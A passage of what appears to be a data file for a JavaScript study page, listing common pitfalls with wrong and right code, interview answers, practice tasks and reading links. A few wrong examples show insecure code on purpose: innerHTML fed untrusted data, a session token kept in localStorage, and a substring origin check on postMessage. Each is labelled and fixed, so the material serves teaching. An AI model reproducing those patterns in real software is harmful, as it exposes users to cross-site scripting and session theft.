   'why': 'Loose equality coerces both sides through a table of rules nobody remembers: "" equals 0, "0" equals false, null equals undefined but not 0. You find it as a validation branch that fires on an empty field, or a comparison that works for numbers and silently misbehaves for strings. Use === everywhere, convert explicitly when you need a number, and treat the coercion table as a historical detail rather than a tool.'},
  {'title': 'Mutating state you did not mean to',
   'wrong': 'const next = state;\nnext.items.push(item);          // state changed too',
   'right': 'const next = { ...state, items: [...state.items, item] };',
   'why': 'Objects and arrays are shared by reference, so a copy of the variable is not a copy of the value. In a UI framework this is worse: the framework compares references to decide what to re-render, so a mutation either does not update the screen or updates it in the wrong place. You find it as a list that changes in two places at once, or a component that will not re-render. Copy at the level you change, and use structuredClone when the shape is deep.'},
  {'title': 'Awaiting inside a forEach',
   'wrong': 'items.forEach(async (i) => { await save(i); });\nconsole.log("done");            // runs before anything saved',
   'right': 'for (const i of items) await save(i);\n// or: await Promise.all(items.map(save));',
   'why': 'forEach ignores the promise its callback returns, so nothing waits and errors disappear into unhandled rejections. You find it as a "done" log before the work, a partial save after a crash, and a function that resolves while requests are still in flight. Use for..of for sequential work with a shared budget, and Promise.all when the work is independent and the volume is sane.'},
  {'title': 'Trusting a value that came from outside',
   'wrong': 'el.innerHTML = comment.body;      // comment came from the API',
   'right': 'el.textContent = comment.body;   // text, not markup',
   'why': 'innerHTML parses whatever string it is given, including an image tag with an onerror handler, which is a complete cross-site scripting attack in one line. You find it when a user posts a comment and the page starts doing something nobody wrote. Use textContent for text, build nodes for structure, sanitise on the server as well, and treat every string from a database, a URL or a form as hostile until proven otherwise.'},
  {'title': 'Doing money in floating point',
   'wrong': 'const total = 0.1 + 0.2;             // 0.30000000000000004\nconst gst = price * 1.18;             // drifts at scale',
   'right': 'work in paise as integers, or use a decimal library',
   'why': 'Number is a float64, so values like 0.1 have no exact representation and small errors accumulate across thousands of rows. You find it as an invoice that is one paisa off, a total that does not match the line items, or a rounding rule that changes when the order of items changes. Store amounts as integer paise, round explicitly at the boundary where money becomes visible, and never compare two computed totals with ===.'},
  {'title': 'Comparing with two equals signs because it is shorter',
   'wrong': """if (status == 0) { retry(); }""",
   'right': """if (status === 0) { retry(); }""",
   'why': 'The loose operator converts first, so an empty string, an empty array and null all pass a check meant for the number zero. You catch it with a lint rule rather than with care, because the bug is invisible at the call site and the fix costs one character.'},
  {'title': 'Reading a let before it is initialised',
   'wrong': """a module level let used by a function that runs during an import cycle""",
   'right': """declare the value before the code that reads it, or pass it in""",
   'why': 'The binding exists but is uninitialised, so the read throws a ReferenceError that names the variable and not the import order. You catch it by moving the read behind a function call, which is why the failure appears and disappears as the module graph changes.'},
  {'title': 'Adding a method to a built in prototype',
   'wrong': """Array.prototype.last = function () { return this[this.length - 1]; };""",
   'right': """function last(arr) { return arr[arr.length - 1]; }""",
   'why': 'Every array on the page gets the method, every library sees it in a for in loop, and a future built in with the same name silently replaces yours. You catch it in review, because the failure shows up in someone else code with no line pointing at yours.'},
  {'title': 'Passing a class method as a callback',
   'wrong': """el.addEventListener("click", this.handleClick);""",
   'right': """el.addEventListener("click", this.handleClick.bind(this));""",
   'why': 'The method is called with no receiver, so this is undefined in strict mode and the handler throws on its first property read. You catch it by using an arrow class field for handlers, which binds once per instance and cannot be lost.'},
  {'title': 'Swallowing an error in an empty catch',
   'wrong': """try { save(); } catch (e) {}""",
   'right': """try { save(); } catch (e) { log(e); throw e; }""",
   'why': 'The failure becomes a silent no-op and the data it should have written is missing, discovered days later by someone else. You catch it by making the catch either handle the error in a way you can name, or rethrow it.'},
  {'title': 'Treating a JSON round trip as a deep clone',
   'wrong': """const copy = JSON.parse(JSON.stringify(state));""",
   'right': """const copy = structuredClone(state);""",
   'why': 'Dates come back as strings, a Map or Set comes back as an empty object, undefined keys vanish, and a circular structure throws. You catch it with a test that asserts the type of a date field after the copy, which is the assertion nobody writes until it breaks.'},
  {'title': 'Using or for a default that can legitimately be zero',
   'wrong': """const limit = options.limit || 10;""",
   'right': """const limit = options.limit ?? 10;""",
   'why': 'Zero, an empty string and false are all valid values that the loose default throws away, so a caller asking for zero rows gets ten. You catch it by reading every default in a signature as a question about which values are meaningful.'},
  {'title': 'Leaking a listener or a timer on every mount',
   'wrong': """window.addEventListener("resize", onResize) inside a function called per mount""",
   'right': """one AbortController per mount, aborted in cleanup""",
   'why': 'Each mount adds a handler that holds its closure and its nodes, so the page gets slower with use and the profiler shows handlers nobody can find. You catch it by taking a heap snapshot before and after ten mount and unmount cycles and comparing the retained listeners.'},
  {'title': 'Trusting fetch to reject on an error status',
   'wrong': """const data = await (await fetch(url)).json();""",
   'right': """const res = await fetch(url); if (!res.ok) throw new Error(res.status);""",
   'why': 'A 404 or a 500 resolves normally, so the code parses an error page as if it were data and fails later with a confusing message. You catch it by asserting response.ok at the one place the request is made, rather than at every caller.'},
  {'title': 'Blocking the main thread with a long synchronous loop',
   'wrong': """for (const row of hundredThousandRows) { render(row); }""",
   'right': """chunk the work and await a macrotask between chunks, or move it to a worker""",
   'why': 'Nothing renders, no click is handled and timers do not fire until the loop ends, so the page looks frozen for a bug that is really one long task. You catch it in the performance panel, where the task bar is one solid block.'},
  {'title': 'Storing a session token in localStorage',
   'wrong': """localStorage.setItem("token", jwt);""",
   'right': """an HttpOnly, Secure, SameSite cookie set by the server""",
   'why': 'Any script on the page can read localStorage, so one XSS bug hands over the session, and the token survives a tab close. You catch it by asking, for every stored secret, which code could read it if an attacker got one line of script into the page.'},
  {'title': 'Checking a postMessage origin with a substring',
   'wrong': """if (event.origin.includes("example.com")) accept(event.data);""",
   'right': """if (event.origin === "https://app.example.com") accept(event.data);""",
   'why': 'An attacker registers a domain with the trusted name inside it and the substring matches, so the check passes for the wrong origin. You catch it by comparing the whole origin string against a list, and by never accepting a wildcard target when sending.'},
 ],
 'interview': [
  {'q': 'What is a closure, and where have you used one?',
   'a': 'A function that keeps a reference to the scope it was created in, so it can read and write variables that are no longer on the stack. I use them for debounce timers, memo caches, module-private state, and every React hook that holds a value between renders.'},
  {'q': 'Explain the event loop in one minute.',
   'a': 'There is one call stack. Synchronous code runs to completion. Async work is handed to the host, which queues a callback when it finishes: promise callbacks go on the microtask queue, timers and I/O on the macrotask queue. After the current task finishes, the microtask queue drains completely, then one macrotask runs, then the loop repeats. That is why .then beats setTimeout(0) and why a long loop freezes the page.'},
  {'q': 'What is the difference between == and ===?',
   'a': '=== compares without coercion. == coerces through a table that produces surprises like "" == 0 being true. I use === and convert explicitly, because the coercion rules are not something a reader should have to simulate.'},
  {'q': 'var, let and const?',
   'a': 'var is function-scoped and hoisted as undefined, so it leaks out of blocks and produces the loop-closure bug. let is block-scoped and in the temporal dead zone until initialised. const is block-scoped and cannot be reassigned, but the object it points at is still mutable.'},
  {'q': 'How do you run async work in parallel and handle failures?',
   'a': 'Promise.all for all-or-nothing, Promise.allSettled when partial success is acceptable, and a chunked loop when the volume would hammer the server. Each has an explicit error policy: all rejects on the first failure, allSettled gives statuses I can filter, and both should be inside a try/catch if the caller cannot handle rejection.'},
  {'q': 'What does await actually do?',
   'a': 'It suspends the async function at that point and returns control to the caller, so the rest of the program keeps running. The function resumes as a microtask when the promise settles. It does not block the thread, which is why a heavy computation after an await still freezes the page.'},
  {'q': 'How does event delegation work and why use it?',
   'a': 'Events bubble from the target up through ancestors, so one listener on a container can handle clicks on any child, including children added later. It saves listeners, works with dynamic lists, and makes cleanup trivial. I find the real target with closest() and read a data attribute from it.'},
  {'q': 'What is the difference between textContent and innerHTML?',
   'a': 'textContent sets text and never parses markup, so it is safe. innerHTML parses the string as HTML, which executes handlers in attributes and is the usual route for cross-site scripting. I use textContent for user data and build nodes for structure.'},
  {'q': 'How does this get its value?',
   'a': 'From the call site: as a method it is the object before the dot, bare it is undefined in strict mode, with new it is the new instance, and with call/apply/bind it is what you pass. Arrow functions have no this of their own and inherit it lexically, which is why they are the fix for handlers that lose their object.'},
  {'q': 'A page feels slow and the profiler shows one long task. How do you fix it?',
   'a': 'Break the task and yield: chunk the work and await a macrotask between chunks so rendering and input can happen, move genuinely heavy computation to a Web Worker, and cut DOM writes by batching them into a fragment. Then measure again, because the long task is often a re-render loop rather than one expensive function.'},
  {'q': 'What is the difference between two and three equals signs, and when is Object.is different again?',
   'a': 'Two converts before comparing, so null equals undefined, zero equals an empty string and an empty array equals false. Three compares type and value, with NaN unequal to itself. Object.is agrees with three except for NaN, which it says equals itself, and negative zero, which it says does not equal positive zero. I write the strict operator everywhere and convert deliberately where data enters the program.'},
  {'q': 'What is the temporal dead zone?',
   'a': 'The span between entering a block and the let or const declaration running, where the binding exists but is uninitialised, so any read throws a ReferenceError. It is not the same as var, which is hoisted with undefined and reads silently. Function declarations hoist with their body; classes and function expressions do not, which is why import order can change whether code works.'},
  {'q': 'Explain the prototype chain.',
   'a': 'A property lookup checks the object, then its prototype, then that prototype prototype, until it reaches null. Methods are shared on the prototype rather than copied per instance, and instanceof walks the same chain looking for a constructor prototype. class is syntax over this, so a subclass instance finds parent methods through the chain.'},
  {'q': 'What does super do, and why must it run before this in a subclass?',
   'a': 'super calls the parent constructor, or the parent method when used inside a method. In a subclass constructor the instance is created by the parent, so touching this before super would read an uninitialised object and throws. A private field declared in the subclass is also installed only after super returns.'},
  {'q': 'When would you use a Map instead of an object?',
   'a': 'When the keys are not strings, when insertion order matters, when I need size, or when the key is an object I want compared by identity. An object stringifies its keys, so 1 and "1" collide, and a __proto__ key is a hazard. For a fixed known shape, an object is still simpler and serialises to JSON without help.'},
  {'q': 'What does a generator give you that an array does not?',
   'a': 'Laziness. A generator produces values on demand, so an endless sequence is fine as long as the consumer stops, and a paginated source is consumed without holding every page. It is also iterable, so for of, spread and destructuring work on it without extra code.'},
  {'q': 'Where does an error inside an un-awaited promise go?',
   'a': 'It becomes an unhandled rejection rather than a throw at the line that created the promise, so a surrounding try never sees it. In a browser it surfaces on the window unhandledrejection event; in Node it can end the process. The fix is to await it or attach a catch where it is created, not to wrap the caller in try.'},
  {'q': 'What does JSON.stringify lose, and what do you use for a deep clone?',
   'a': 'It drops functions and undefined, turns dates into strings, turns NaN and Infinity into null, flattens a Map or Set to an empty object, and throws on a BigInt or a cycle. structuredClone keeps dates, maps, sets, buffers and cycles, and throws on functions. So structuredClone for data, JSON only when the target really is JSON.'},
  {'q': 'Why is nullish coalescing different from or?',
   'a': 'The or operator falls back on any falsy value, so zero, an empty string and false are replaced by the default. Nullish coalescing falls back only on null or undefined, which is what a default should do for a count, a price or an empty string. Mixing either with the other operators needs parentheses, by design.'},
  {'q': 'Name three common sources of a memory leak in a browser.',
   'a': 'A listener on window that is never removed, a timer that keeps running after the component is gone, and a cache keyed by DOM nodes with no eviction. A closure that captures a detached node is the mechanism behind all three. WeakMap and an AbortController per mount are the fixes I reach for first.'},
  {'q': 'When is requestAnimationFrame the right tool rather than a debounce?',
   'a': 'When the work is a visual update driven by an event that fires faster than the screen refreshes, such as scroll or pointer move. A debounce delays the work until the events stop, which is wrong for anything that should track the scroll. A frame callback runs once before the next paint, so many events become one read and one write.'},
  {'q': 'What does defer change about a script?',
   'a': 'It downloads in parallel with parsing and runs after the document is parsed, in document order, before DOMContentLoaded. async also downloads in parallel but runs as soon as it arrives, so order is not guaranteed. A module script is deferred by default, which is one reason modern code rarely needs the attribute.'},
  {'q': 'Why does a request work in curl but fail in the browser?',
   'a': 'CORS. The browser enforces the server permission and refuses to expose a cross-origin response without a matching Access-Control-Allow-Origin, and a non-simple request needs a preflight OPTIONS the server must answer. curl has no such rule, so the server may be answering the request perfectly while the browser throws a type error.'},
  {'q': 'How does a Content Security Policy reduce the impact of an XSS bug?',
   'a': 'It tells the browser which sources may load and refuses inline script, so an injected script tag does not execute even when the escaping was wrong somewhere. It does not fix the bug, and it does not stop an injection that only reads data, but it turns a full session takeover into a broken page. It is the second line, not the first.'},
 ],
 'practice': [
  {'task': 'Build a search box with debounce, request cancellation and out-of-order protection, and prove it in the network panel.',
   'good': 'One request per pause, cancelled requests visible as cancelled, and no unhandled rejection in the console. A good answer explains what would break without the AbortController.'},
  {'task': 'Write the log-order puzzle from the worked example, predict the output, then verify and explain each line.',
   'good': 'A correct prediction with the reasoning: synchronous code, then microtasks in order, then the timer. A good answer connects it to a real bug where an awaited write had not landed yet.'},
  {'task': 'Take a list of 1,000 rows rendered from an API and make it interactive without a listener per row and without jank.',
   'good': 'Event delegation with closest(), batched DOM writes through a fragment, and a measured improvement in interaction time. A good answer says how it would virtualise if the list were 50,000 rows.'}],
 'next': [
  ('MDN, JavaScript guide', 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide'),
  ('javascript.info, the modern tutorial', 'https://javascript.info/'),
  ('MDN, Concurrency model and the event loop', 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Event_loop'),
  ('You Don\'t Know JS Yet (free online)', 'https://github.com/getify/You-Dont-Know-JS'),
  ('The event loop, the full page', 'https://kkrishna11.github.io/shipped-plan/skill/event-loop/'),
 ],
}
